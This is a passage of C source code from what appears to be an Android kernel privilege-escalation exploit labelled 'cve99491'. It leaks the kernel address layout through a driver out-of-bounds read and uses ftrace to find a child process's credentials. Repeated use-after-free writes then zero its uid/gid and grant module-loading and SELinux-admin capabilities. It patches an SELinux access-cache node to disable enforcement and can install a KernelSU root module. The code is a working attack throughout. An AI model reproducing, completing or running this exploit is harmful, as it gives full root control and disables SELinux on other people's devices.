        else if (!strcmp(argv[i], "--syms") && i + 1 < argc)
            syms = argv[++i];
        else {
            usage(argv[0]);
            return 2;
        }
    }

    printf("[*] spray=%ld spread=%ldms\n", spray_n, spread_ms);

    /* Coordination/proof files are recreated per run; a stale go.flag
     * would let the child leave its wait loop early. */
    unlink("/data/local/tmp/go.flag");
    unlink("/data/local/tmp/ksu.cfg");
    unlink("/data/local/tmp/cve99491.out");
    unlink("/data/local/tmp/cve99491.exec.out");
    unlink("/data/local/tmp/cve99491.sh.out");
    unlink("/data/local/tmp/cve99491.ksu.out");
    /* The final stage runs with fsuid 0 after the credential patch and
     * cannot create files in this 0771 directory (other has x only).
     * Pre-create the proof files world-writable so its opens keep
     * working past the fsuid change. */
    {
        static const char *logs[] = {
            "/data/local/tmp/cve99491.out",
            "/data/local/tmp/cve99491.exec.out",
            "/data/local/tmp/cve99491.sh.out",
            "/data/local/tmp/cve99491.ksu.out",
        };

        for (unsigned i = 0; i < sizeof(logs) / sizeof(logs[0]); i++) {
            int lf = open(logs[i], O_CREAT | O_WRONLY, 0666);

            if (lf >= 0) {
                fchmod(lf, 0666);
                close(lf);
            }
        }
    }

    {
        cpu_set_t set;

        CPU_ZERO(&set);
        CPU_SET(cpu, &set);
        if (sched_setaffinity(0, sizeof(set), &set) != 0) {
            perror("sched_setaffinity");
            return 1;
        }
    }

    /* 1. KASLR: worker.func low/high through the wacom OOB read. */
    unsigned lo = 0, hi = 0;
    int leak_ok = 0;

    for (int a = 0; a < 4 && !leak_ok; a++) {
        if (a)
            usleep(200000);
        if (leak_word(2288, &lo) == 0 && leak_word(2289, &hi) == 0)
            leak_ok = 1;
    }
    if (!leak_ok) {
        fprintf(stderr, "[-] KASLR leak failed\n");
        return 1;
    }
    unsigned long long worker = ((unsigned long long)hi << 32) | lo;
    unsigned long long slide = worker - SYM_UHID_WORKER;

    printf("[+] worker.func = %#llx  slide = %#llx\n", worker, slide);

    /* 2. Trace window: the world-writable kmem/rss_stat trigger enables
     *    kmem_cache_alloc/kmalloc for the shell; the child's exec then
     *    exposes its committed cred and SELinux blob in the raw ring. */
    if (trace_prepare() != 0) {
        fprintf(stderr, "[-] trace prepare failed\n");
        return 1;
    }
    if (spray_setup() < 0)
        return 1;

    unsigned char *raw = malloc(TRACE_BUF_BYTES);

    if (!raw) {
        fprintf(stderr, "[-] trace buffer alloc failed\n");
        return 1;
    }

    /* 3. Spawn the wait child and capture its exec cred.  The first
     *    allocation of the window is the committed exec cred; a window
     *    with fewer than two cred/blob pairs never contained it. */
    unsigned long long R = 0;
    pid_t child = -1;
    int go = -1, st = -1;

    for (int i = 0; i < 96 && !R; i++) {
        int g = -1, s = -1;
        int hello_ok = 0;
        pid_t c = spawn_wait_child(cpu, &g, &s);

        if (c < 0)
            break;
        trace_reset();
        trace_wr(TR_PATH "/tracing_on", "1");
        (void)!write(g, "A", 1);
        /* The child writes CHILD_HELLO after execve completes, i.e. after
         * prepare_creds allocated and commit_creds installed the live
         * cred.  Waiting for it instead of a fixed sleep puts that
         * allocation in every trace window even under load. */
        {
            uint32_t h = 0;
            int hn = read_full(s, &h, sizeof(h));

            hello_ok = hn == 0 && h == CHILD_HELLO;
            if (!hello_ok)
                printf("[-] child %d exec handshake failed (n=%d)\n",
                       (int)c, hn);
        }
        trace_wr(TR_PATH "/tracing_on", "0");
        long n = trace_read_cpu(cpu, raw, TRACE_BUF_BYTES);

        if (n > 0) {
            (void)trace_cred_ptr(raw, n, (int)c);
            printf("[*] trace pairs=%d\n", g_npairs);
            if (hello_ok && g_npairs >= 2) {
                R = g_pair_cred[0];
                child = c;
                go = g;
                st = s;
            }
        }
    }
    free(raw);
    if (!R) {
        fprintf(stderr, "[-] no reachable child cred\n");
        return 1;
    }
    printf("[+] child %d cred = %#llx (direct vals path)\n", (int)child, R);

    /* 4. Locate the live cred with a userspace oracle: a direct vals
     *    store at cred+0x10 leaves sgid = 0x000e0005 and euid = 0,
     *    which the child reports through the status pipe. */
    unsigned long long cand[12], live = 0;
    int nc = 0;

    for (int k = 0; k < g_npairs && nc < 12; k++)
        cand[nc++] = g_pair_cred[k];
    for (int k = 0; k < g_tr_npts && nc < 12; k++) {
        int dup = 0;

        for (int j = 0; j < nc; j++)
            if (cand[j] == g_tr_ptrs[k])
                dup = 1;
        if (!dup)
            cand[nc++] = g_tr_ptrs[k];
    }
    if (!nc)
        cand[nc++] = R;
    printf("[*] probing %d cred candidates (first=%#llx)\n", nc, cand[0]);
    for (int k = 0; k < nc; k++)
        printf("[*] cand[%d]=%#llx\n", k, cand[k]);
    for (int k = 0; k < nc && !live; k++) {
        /* The exec cred is the first allocation in the window; give it
         * more attempts than the aliases. */
        int tries = k == 0 ? 4 : 2;

        for (int t = 0; t < tries && !live; t++) {
            uint32_t eu = 0xffffffffu;

            if (direct_uaf_write(cand[k] + 0x10, spray_n, spread_ms) < 0)
                continue;
            spray_drain();
            if (write(go, "E", 1) != 1)
                break;
            if (read_full(st, &eu, sizeof(eu)) != 0)
                break;
            printf("[*] cand %d/%d try %d euid=%u\n", k + 1, nc, t + 1, eu);
            if (eu == 0)
                live = cand[k];
        }
    }
    if (!live) {
        fprintf(stderr, "[-] no live cred among %d candidates\n", nc);
        return 1;
    }
    R = live;
    printf("[+] live cred %#llx via euid oracle\n", R);

    /* 5. Capabilities: two overlapping stores pin the bits finit_module
     *    (CAP_SYS_MODULE), the enforce write (CAP_MAC_ADMIN) and the
     *    /data/adb opens (CAP_DAC_OVERRIDE) need; a third store keeps
     *    them in cap_bset for exec'd ksud children.  Each store is an
     *    independent UAF fire, so the loop reads eff/bnd back from the
     *    child's /proc/self/status and re-fires only the missing parts.
     *    W3 runs last: its code word is what leaves cap_bset = 0xe. */
    uint64_t caps[6] = { 0, 0, 0, 0, 0, 0 };
    int caps_ok = 0;

    for (int round = 0; round < 8 && !caps_ok; round++) {
        int fired_w2 = 0;
        int need_prm = (caps[2] & 0x0005000e0005000eULL) !=
                       0x0005000e0005000eULL;

        /* W@0x2e gives permitted low = 0xe; W@0x32 adds 0x00050000 but its
         * tail zeroes permitted high bytes 2/3, so W1 at 0x36 must follow
         * whenever either store fires. */
        if (need_prm) {
            (void)direct_uaf_write(R + 0x2e, spray_n, spread_ms);
            spray_drain();
            (void)direct_uaf_write(R + 0x32, spray_n, spread_ms);
            spray_drain();
        }
        if ((caps[0] & 0x000000000000000eULL) != 0x000000000000000eULL ||
            need_prm) {
            (void)direct_uaf_write(R + 0x36, spray_n, spread_ms);
            spray_drain();
        }
        if ((caps[0] & 0x0000000e00050000ULL) != 0x0000000e00050000ULL) {
            (void)direct_uaf_write(R + 0x3a, spray_n, spread_ms);
            spray_drain();
            fired_w2 = 1;
        }
        if ((caps[0] & 0x0005000000000000ULL) != 0x0005000000000000ULL ||
            (caps[1] & 0xffffULL) != 0x0eULL || fired_w2) {
            (void)direct_uaf_write(R + 0x3e, spray_n, spread_ms);
            spray_drain();
        }
        /* The real uid/gid must match euid/egid, or exec treats the
         * transition as setid-like and cancels ambient: 5.10's
         * __is_setuid() compares new->euid with old->uid (the real uid).
         * The +0x4 zero store also clears gid; +0x18 clears egid (and
         * fsuid, already 0). */
        if (caps[3] != 0) {
            (void)direct_uaf_write_syn(R + 0x4, spray_n, spread_ms);
            spray_drain();
        }
        if (caps[5] != 0) {
            (void)direct_uaf_write_syn(R + 0x18, spray_n, spread_ms);
            spray_drain();
        }
        memset(caps, 0, sizeof(caps));
        if (write(go, "C", 1) != 1 || read_full(st, caps, sizeof(caps)) != 0)
            break;
        printf("[*] cap_effective=%#llx cap_bnd=%#llx cap_permitted=%#llx "
               "ruid=%llu rgid=%llu egid=%llu\n",
               (unsigned long long)caps[0], (unsigned long long)caps[1],
               (unsigned long long)caps[2], (unsigned long long)caps[3],
               (unsigned long long)caps[4], (unsigned long long)caps[5]);
        if (caps[0] == 0x0005000e0005000eULL &&
            (caps[1] & 0xffffULL) == 0x0eULL &&
            (caps[2] & caps[0]) == caps[0] &&
            caps[3] == 0 && caps[4] == 0 && caps[5] == 0)
            caps_ok = 1;
    }
    if (!caps_ok) {
        fprintf(stderr, "[-] caps incomplete (eff=%#llx bnd=%#llx)\n",
                (unsigned long long)caps[0], (unsigned long long)caps[1]);
        if (go >= 0) {
            char q = 'Q';

            (void)!write(go, &q, 1);
        }
        _exit(1);
    }

#ifndef DITING_NO_KSU
    /* 6. Hand the KSU stage its slide and symbol path; the command pipe
     *    is dead after the domain move, so it is a file. */
    {
        int kf = open("/data/local/tmp/ksu.cfg",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);

        if (kf >= 0) {
            char kb[320];
            int kn = snprintf(kb, sizeof kb, "inline %#llx %s\n", slide,
                              syms);

            (void)!write(kf, kb, (size_t)kn);
            close(kf);
        }
    }
#else
    (void)syms;
#endif

    /* 7. AVC grant: fsuid 0 lets the child open the root-owned enforce
     *    file through the owner DAC bits; its denied write allocates the
     *    security:setenforce decision node.  AVD_FLAGS_PERMISSIVE
     *    (node+28) makes avc_denied() return 0 for that cached decision,
     *    so the child's own setenforce store is allowed and no
     *    selinux_state memory is touched. */
    int avc_ok = 0;

#ifndef DITING_NO_KSU
    if (ksu_preprepare_module(slide, syms) != 0)
        printf("[-] module pre-patch failed\n");
#endif
    (void)direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms);
    spray_drain();
    for (int round = 0; round < 4 && !avc_ok; round++) {
        struct {
            uint64_t cand[4];
            uint32_t ncand;
            uint32_t open_ok;
            uint32_t oerr;
            uint32_t fsuid;
            uint32_t pre_enf;
            uint32_t post_enf;
        } rb;
        uint32_t enf = 0xffffffffu;

        memset(&rb, 0, sizeof(rb));
        if (write(go, "B", 1) != 1)
            break;
        if (read_full(st, &rb, sizeof(rb)) != 0)
            break;
        printf("[*] avc: round %d pre=%u open=%u errno=%u fsuid=%u "
               "post=%d candidates=%u", round + 1, rb.pre_enf, rb.open_ok,
               rb.oerr, rb.fsuid, (int)rb.post_enf, rb.ncand);
        for (unsigned k = 0; k < rb.ncand && k < 4; k++)
            printf(" %#llx", (unsigned long long)rb.cand[k]);
        printf("\n");
        if (!rb.open_ok) {
            (void)direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms);
            spray_drain();
            continue;
        }
        if (rb.post_enf != 1) {
            printf("[-] avc: setenforce write was not denied "
                   "(pre=%u post=%u); refusing to patch\n",
                   rb.pre_enf, rb.post_enf);
            break;
        }
        if (!rb.ncand || !rb.cand[0]) {
            printf("[-] avc: no candidate node\n");
            break;
        }
        /* Newest candidate first: security:setenforce is checked after
         * the (prewarmed) open/file decisions.  One real sweep only; a
         * failed sweep stops instead of blindly re-firing. */
        for (int ci = (int)(rb.ncand > 4 ? 4 : rb.ncand) - 1;
             ci >= 0 && !avc_ok; ci--) {
            for (int t = 0; t < 2 && !avc_ok; t++) {
                (void)direct_uaf_write(rb.cand[ci] + 28, spray_n, spread_ms);
                spray_drain();
                if (write(go, "R", 1) != 1)
                    break;
                if (read_full(st, &enf, sizeof(enf)) != 0)
                    break;
                printf("[*] avc: cand[%d] try %d enforce=%u\n",
                       ci, t + 1, enf);
                if (enf == 0)
                    avc_ok = 1;
            }
        }
        break;
    }
    if (!avc_ok) {
        fprintf(stderr, "[-] avc: setenforce grant failed\n");
        /* Do not tear down devices or spray on the failure path: another
         * trigger can turn a bad node into a panic.  Stop the oracle
         * child and leave immediately. */
        if (go >= 0) {
            char q = 'Q';

            (void)!write(go, &q, 1);
        }
        _exit(1);
    }
    printf("[+] avc: shell setenforce granted\n");

    /* 8. Release the child: it was blocked in read(3) with the shell
     *    domain checked at syscall entry, so this byte is delivered
     *    regardless of later changes.  go.flag then lets it run the KSU
     *    stage. */
    printf("[*] releasing child (flag-gated)\n");
    (void)!write(go, "X", 1);
    {
        int gg = open("/data/local/tmp/go.flag",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);

        if (gg >= 0) {
            (void)!write(gg, "1", 1);
            close(gg);
        }
    }

    /* 9. Wait (bounded) for the child's final shell proof to land.  The KSU
     *    build runs finit_module + ksud install inside the child before it
     *    opens cve99491.sh.out, so give it a larger window. */
    {
#ifdef DITING_NO_KSU
        long dl = now_ms() + 30000;
#else
        long dl = now_ms() + 180000;
#endif

        while (now_ms() < dl) {
            int sf = open("/data/local/tmp/cve99491.sh.out", O_RDONLY);

            if (sf >= 0) {
                char sb[64];
                ssize_t sn = read(sf, sb, sizeof(sb));

                close(sf);
                if (sn > 0)
                    break;
            }
            usleep(100000);
        }
#ifdef DITING_NO_KSU
        printf("[*] child final stage finished (ksu disabled)\n");
#else
        printf("[*] child final stage finished (ksu enabled)\n");
#endif
    }
    usleep(2000000);
    {
        static const char *paths[] = {
            "/data/local/tmp/cve99491.ksu.out",
            "/data/local/tmp/cve99491.out",
            "/data/local/tmp/cve99491.exec.out",
            "/data/local/tmp/cve99491.sh.out"
        };

        for (int k = 0; k < 4; k++) {
            int pf = open(paths[k], O_RDONLY);

            if (pf < 0) {
                printf("[-] no %s\n", paths[k]);
                continue;
            }
            char pb[2048];
            ssize_t pn = read(pf, pb, sizeof(pb) - 1);

            close(pf);
            if (pn > 0) {
                pb[pn] = 0;
                printf("---- %s ----\n%s\n---------------------\n",
                       paths[k], pb);
            }
            unlink(paths[k]);
        }
        unlink("/data/local/tmp/go.flag");
    }
    {
        int status = 0;

        for (int w = 0; w < 30; w++) {
            pid_t r = waitpid(child, &status, WNOHANG);

            if (r == child) {
                printf("[+] child shell exited status=%#x\n", status);
                break;
            }
            usleep(100000);
        }
    }
    spray_release();
    printf("[+] done\n");
    return 0;
}
